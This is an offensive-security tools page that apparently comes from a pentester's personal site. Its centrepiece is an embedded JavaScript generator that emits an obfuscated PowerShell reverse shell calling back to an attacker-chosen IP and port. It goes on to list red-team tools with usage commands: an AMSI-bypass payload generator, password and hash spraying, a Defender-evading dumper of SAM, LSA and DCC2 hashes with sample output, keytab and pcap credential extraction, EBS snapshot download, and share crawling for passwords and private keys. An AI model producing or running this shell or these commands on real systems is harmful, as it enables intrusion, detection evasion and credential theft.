---
# the default layout is 'page'
icon: fas fa-tools
order: 5
---
# AD Mindmap 
[Repo Link](https://orange-cyberdefense.github.io/ocd-mindmaps/img/mindmap_ad_dark_classic_2025.03.excalidraw.svg)

# Powershell Payload Gen
<div class="container">
    <div class="row">
        <div class="col-md-6">
            <form>
                <div class="form-group">
                    <label for="ip">IP Address</label>
                    <input type="text" class="form-control" id="ip" placeholder="191.168.x.x" />
                </div>
                <div class="form-group">
                    <label for="port">Port</label>
                    <input type="text" class="form-control" id="port" placeholder="9001" />
                </div>
                <button type="button" class="btn btn-primary mt-2" onclick="generateCode()">Generate</button>
            </form>
        </div>
    </div>
    <div class="row mt-4" id="outputContainer" style="display: none;">
        <div class="col-12">
            <div id="output" class="p-3 bg-dark text-white rounded" style="white-space: pre-wrap; font-family: monospace;"></div>
        </div>
    </div>
</div>

<script>
    function getRandomVariable() {
        const chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ';
        let varName = '';
        for (let i = 0; i < Math.floor(Math.random() * 5) + 5; i++) {
            varName += chars[Math.floor(Math.random() * chars.length)];
        }
        return varName;
    }

    function generateByteArray(variableName) {
        return `[byte[]]$${variableName} = New-Object byte[] 65535;`;
    }

    function generateCode() {
        const ip = document.getElementById("ip").value;
        const port = document.getElementById("port").value;

        if (!ip || !port) {
            alert("Please enter both IP and port");
            return;
        }

        const varClient = getRandomVariable();
        const varStream = getRandomVariable();
        const varBytes = getRandomVariable();
        const varData = getRandomVariable();
        const varSendback = getRandomVariable();
        const varSendback2 = getRandomVariable();
        const varSendbyte = getRandomVariable();
        const varI = getRandomVariable();
        const varEncoding = Math.random() < 0.5 ? "ASCII" : "UTF8";
        const flushMethod = Math.random() < 0.5 ? "$stream.Flush();" : "[System.Threading.Thread]::Sleep(100);";

        const byteArrayInit = generateByteArray(varBytes);

        const powershellTemplate = `
$${varClient}=New-Object System.Net.Sockets.TCPClient("${ip}",${port});$${varStream}=$${varClient}.GetStream();${byteArrayInit}while(($${varI}=$${varStream}.Read($${varBytes},0,$${varBytes}.Length)) -ne 0){$${varData}=(New-Object -TypeName System.Text.${varEncoding}Encoding).GetString($${varBytes},0,$${varI});$${varSendback}=try{iex $${varData} 2>&1 | Out-String}catch{\$_};$${varSendback2}=$${varSendback}+"[>] ";$${varSendbyte}=([text.encoding]::${varEncoding}).GetBytes($${varSendback2});$${varStream}.Write($${varSendbyte},0,$${varSendbyte}.Length);${flushMethod}};$${varClient}.Close();
        `.replace(/\s+/g, ' ').replace(/\s?;\s?/g, ';').replace(/\s?{\s?/g, '{').trim();

        document.getElementById("output").innerText = powershellTemplate;
        document.getElementById('outputContainer').style.display = 'block';
    }
</script>


# 🛠  Tools Collection

<details>
<summary><strong>🛠 Powershell Payload Generator Tool</strong></summary>

- Always Generate unique Random words in payload.
- AMSI Bypass.
- Fast & Efficient

**Repo link:** [link](https://github.com/0xmrsecurity/All_Fast/blob/main/Generate-Payload/windows/Sl0t.sh)

### Usage
```bash
./Slot.sh --lhost 192.168.x.x --lport 9001 --sport 8000
```

</details>


<details>
<summary><strong>🌐 IOXIDResolver</strong></summary>

- Resolve all IP Address of the Machine (IPv4 and IPv6 Both).
- Resolve all interface Address.
- Also Resolve the hostname.

**Repo link:** [link](https://github.com/mubix/IOXIDResolver/blob/main/IOXIDResolver.py)

### Usage
```bash
python3 IOXIDResolver.py -t 192.168.xx.xx
```

</details>


<details>
<summary><strong>🥅 NetSpray</strong></summary>

- Spray Passwords and Hash in all Protocols.

**Repo link:** [link](https://github.com/0xmrsecurity/NetExec-Stuff)

### Usage
```bash
NetSpray <protocols|all> <targets> -u <username> [-p <password> | -H <hash>]
```

</details>


<details>
<summary><strong>🌐 username-anarchy </strong></summary>

- Generating variation of usernames.

**Repo links:**
- [username-anarchy](https://github.com/urbanadventurer/username-anarchy)
- [GenUser_list](https://github.com/0xmrsecurity/All_Fast/blob/main/Generate-Userlist/GenUser_list.sh)

### Usage
```bash
./username-anarchy -i users.txt > valid-user.lst
```

```bash
./GenUser_list.sh -h
*****************************************
*           GenUser_list.sh             *
*****************************************
Usage: ./GenUser_list.sh -i input_user.lst
```

</details>


<details>
<summary><strong>🌐 KeyTabExtract</strong></summary>

- Extract creds from keytab file.

**Repo link:** [KeyTabExtract](https://github.com/sosdave/KeyTabExtract/blob/master/keytabextract.py)

### Usage
```bash
python3 KeyTabExtract.py /path/to/krb5.keytab
```

**Example Output:**
```bash
└─# python3 KeyTabExtract.py /home/0xmr/krb5.keytab
[*] RC4-HMAC Encryption detected. Will attempt to extract NTLM hash.
[*] AES256-CTS-HMAC-SHA1 key found. Will attempt hash extraction.
[*] AES128-CTS-HMAC-SHA1 hash discovered. Will attempt hash extraction.
[+] Keytab File successfully imported.
        REALM : AI.LOC
        SERVICE PRINCIPAL : UUCP$/
        NTLM HASH : fa1a60293357xxxxxe99b306e406537
        AES-256 HASH : 6de7510ba5a852dc1dea141a8bda6xxxxxx25db6d04a133713feaddbbc19f6ba8
        AES-128 HASH : 5dde7468f96xxxxxfb326cb09ac28ee0
```

</details>


<details>
<summary><strong>🌐 trufflehog</strong></summary>

- Find .git File leaks.

**Repo link:** [trufflehog](https://github.com/trufflesecurity/trufflehog)

### Usage
```bash
trufflehog file://$(pwd)   # It scan the current Directory for Git leaks....
```

</details>


<details>
<summary><strong>🌐 PCredz && netcredz</strong></summary>

- PCredz is a tool written in python that can extract clear-text credentials such as credit card numbers, POP, SMTP, FTP, Kerberos AS-REQ hashes from a network packet capture or a live interface.

**Repo links:**
- [PCredz](https://github.com/lgandx/PCredz)
- [netcredz](https://raw.githubusercontent.com/joey-melo/netcredz/refs/heads/main/netcredz.py)

### Usage
```bash
# Extract Secrets
./pcredz -f file.pcap
hashcat -m 5600 NTLMv2.txt /usr/share/wordlist/rockyou.txt

# Focus on cleartext credentials only
./Pcredz -f capture.pcap --disable NTLM --disable Kerberos

./pcredz -i eth0 -v      # Capture live Interface

# netcredz
python3 netcredz -f capture.pcap
```

</details>


<details>
<summary><strong>🚈 silph.exe</strong></summary>

- This tool will able to bypass and Dump all secrets like Sam hashes, lsa and dcc2 Hashes.
- Non Detectable by Defender.

**Repo link:** sliph.exe

### Usage
```bash
PS C:\Users\Administrator\Desktop> ./silph.exe -dcc2 -lsa -sam

███████╗██╗██╗     ██████╗ ██╗  ██╗
██╔════╝██║██║     ██╔══██╗██║  ██║
███████╗██║██║     ██████╔╝███████║
╚════██║██║██║     ██╔═══╝ ██╔══██║
███████║██║███████╗██║     ██║  ██║
╚══════╝╚═╝╚══════╝╚═╝     ╚═╝  ╚═╝
    Stealthy In-Memory Password Harvester

  "Well… I think I wanted to be like Eris."
[*] Dumping local SAM hashes
Name: Administrator
RID: 500
NT: 2dfe3378335xxxxxx764e581b856a662a

Name: DefaultAccount
RID: 503
NT: <empty>

Name: WDAGUtilityAccount
RID: 504
NT: 58f8e0214xxxxxxbc2c5f82fb7cb47ca1
Name: tyler
RID: 1008
NT: 1fceba8xxxxxxxxx15fb40e29c86b01f6

Name: sshd
RID: 1009
NT: f450335b6xxxxxxxxx1d44aa53bafb591

[*] Dumping LSA Secrets
[*] DPAPI_SYSTEM
dpapi_machinekey: 0x0e88ce11d311dxxxxx22ac2708a4d707e00be
dpapi_userkey: 0x8b68be9ef724xxxxxxxxx3559e10078e36e8ab32
[*] NL$KM
NL$KM: 0x8dd28e6754cxxxxxxx953b95b46a2b366
```

</details>


<details>
<summary><strong>🐒 Ip2cloud & ip2provider</strong></summary>

- Both tools help us to find the vendor IP, where it is hosted like AWS, GCP, Azure or etc...

**Repo links:**
- [ip2cloud Github](https://github.com/devanshbatham/ip2cloud)
- [ip2provider Github](https://github.com/oldrho/ip2provider)

### Usage
```bash
echo $IP | ip2cloud
```

```bash
./ip2provider.py $IP
```

</details>


<details>
<summary><strong>⛷️ cloudfox</strong></summary>

- CloudFox helps you gain situational awareness in unfamiliar cloud environments.
- It’s an open source command line tool created to help penetration testers and other offensive security professionals find exploitable attack paths in cloud infrastructure.

**Repo link:** [Cloudfox Github](https://github.com/BishopFox/cloudfox)

### Usage
```bash
# Create a profile
aws configure --profile <Profile Name>

# Got some pentesting stuff
cloudfox aws --profile <Profile Name> all-checks

  cloudfox aws inventory 
  cloudfox aws principals
  cloudfox aws all-checks
```

</details>


<details>
<summary><strong>☁️ pmapper</strong></summary>

- AWS IAM privilege escalation / permissions graphing tool.
- Builds a graph of principals and their effective permissions.
- Helps identify privilege escalation paths and visualize IAM relationships.

### Usage

```bash
# Create the graph for a specific profile and region(s)
pmapper --profile <$PROFILE> graph create --include-regions <$REGION>

# Visualize the graph (SVG output)
pmapper --account <$ACCOUNT_ID> visualize --filetype svg

# Example
pmapper --account 950639281904 visualize --filetype svg
```

</details>



<details>
<summary><strong>💀 dsnap</strong></summary>

- Gold Mine tool to find the snapshot and Download it (EBS = They are like virtual Machine Hardisk.)

**Repo link:** [dsnap](https://github.com/dsnap/dsnap)  
**Resources Blog:** [link](https://www.techwithtyler.dev/cloud-security/tools/dsnap)

### Usage
```bash
# Configure Profile
aws configure --profile <ProfileName>

# list snapshot id's
dsnap --profile <profileName> --region <awsRegion> list

# Download snapshots
dsnap --profile <profileName> --region <awsRegion> get <snapshot id>
```

</details>


<details>
<summary><strong>⛷️ Snyk && OpenGrep</strong></summary>

- Gold Mine Tool for Source Code Review. Find Open Vulnerability in Open Source Codes.

### Snyk Usage
```bash
# Scan Current Directory Files
snyk code test .

# Normal Scan
snyk test
```

### OpenGrep Usage
```bash
# Auto Scan
opengrep scan --config auto .

# Scan OWASP TOP 10
opengrep scan --config p/owasp-top-ten .

# Scan Python files for vulnerblities
opengrep scan --config p/python file.py

# Scan javascript files for vuln
opengrep scan --config p/javascript file.js
```

</details>



<details>
<summary><strong>🕷️ MANSPIDER</strong></summary>

- MANSPIDER is a tool that allows us to crawl through network shares to find clear text credentials. It uses regex filters to identify passwords saved within filetypes such as docx, xlsx, xml etc.

### Flags
- `-c` → content regex parser (content like pass, cred, api)
- `-e` → file extension parser (extension like txt py exe conf)
- `-f` → file name parser (file name file1 file2 file2)

### Usage Examples
```bash
# Searching for filenames with creds
manspider $IP -c uid description deleteAllUsers Domain Server Dump BindPass BindUser Pass User passw password passwd pwd credentials creds secret user fresher token apikey api_key connectionstring conn_str -e py sh rb ps1 xlsx csv docx pdf txt xml json yaml yml ini conf cfg properties env log md rtf odt -d $DOMAIN -u '$USER' -p '$PASS'

# Searching for spreadsheets with *password* in the filename
manspider $IP -f passw pass password passwd pwd cred creds secret secrets token tokens auth login logon key keys -e xlsx csv ods tsv xlsm xls -d $DOMAIN -u $USER -p $PASSWD

# Searching for documents containing passwords
manspider $IP -c passw password passwd pwd credentials creds secret token apikey api_key connectionstring conn_str -e xlsx csv docx pdf txt xml json yaml yml ini conf cfg properties env log md rtf odt -d $DOMAIN -u $USER -p $PASSWD

# Searching for SSH keys
manspider $IP -e ppk rsa pem ssh pub asc gpg pgp -o -f id_rsa id_dsa id_ecdsa id_ed25519 id_xmss known_hosts authorized_keys -d $DOMAIN -u $USER -p $PASSWD
manspider $IP -e '' -c 'BEGIN .{1,10} PRIVATE KEY' -d $DOMAIN -u $USER -p $PASSWD

# Searching for password manager files
manspider $IP -e kdbx kdb 1pif agilekeychain opvault lpd dashlane psafe3 enpass bwdb msecure stickypass pwm rdb safe zps pmvault mywallet jpass pwmdb kwallet keeweb pass -d $DOMAIN -u $USER -p $PASSWD

# Searching for certificates & crypto material
manspider $IP -e pfx pk12 pkcs12 pkcs8 pem key crt cer csr jks keystore keys der p12 p7b p7c p8 spc pvk snk aes -d $DOMAIN -u $USER -p $PASSWD

# Searching for config & environment files (high value targets)
manspider $IP -e conf cfg ini env properties yaml yml toml xml json -c passw password passwd secret token apikey connection -d $DOMAIN -u $USER -p $PASSWD

# Searching for backup & sensitive archive files
manspider $IP -f backup bak old dump shadow ntds sam system security -e zip tar gz 7z rar bak bkp old sql dump -d $DOMAIN -u $USER -p $PASSWD

# Searching for browser stored credentials
manspider $IP -f logins cookies places history -e sqlite db json -d $DOMAIN -u $USER -p $PASSWD

# Searching for VPN / RDP / Network config files
manspider $IP -e ovpn rdp pcf vpn -f vpn rdp remote gateway -d $DOMAIN -u $USER -p $PASSWD

# Searching for scripts that may contain hardcoded creds
manspider $IP -e ps1 psm1 bat cmd sh bash zsh py rb pl vbs js ts -c passw password passwd secret token apikey credential -d $DOMAIN -u $USER -p $PASSWD
```

</details>


<details>
<summary><strong>🫍 ADSense</strong></summary>

- Map Important thinks in AD.

**Repo link:** [ADSense](https://github.com/investigato/ADSense)

### Usage
```bash
adsense -d google.local -u user -p 'password' --dc $IP
adsense -d google.local -u user -p 'password' --dc $IP --ldaps
```
</details>

<details>
<summary><strong>🤖 Crawlofduty</strong></summary>

- Map Important thinks in AD shares.

**Repo link:** [crawlofduty](https://github.com/investigato/crawlofduty)

### Usage
```bash
crawlofduty -d $DOMAIN -u USER -p 'PASS' -i $DOMAIN
crawlofduty -u '$USER' -p '$PASS' -d $DOMAIN -r -k --target-ip $FQDN --show
crawlofduty -u '$USER' -p '$PASS' -d $DOMAIN -r -k --target-ip $FQDN --yolo
```
</details>

<details>
<summary><strong>🐕‍🦺 GriffonAD</strong></summary>

- Map bloodhound data.

**Repo link:** [GriffonAD](https://github.com/shellinvictus/GriffonAD)

### Usage
```bash
griffon *.json
griffon bloodhound.zip
```
</details>
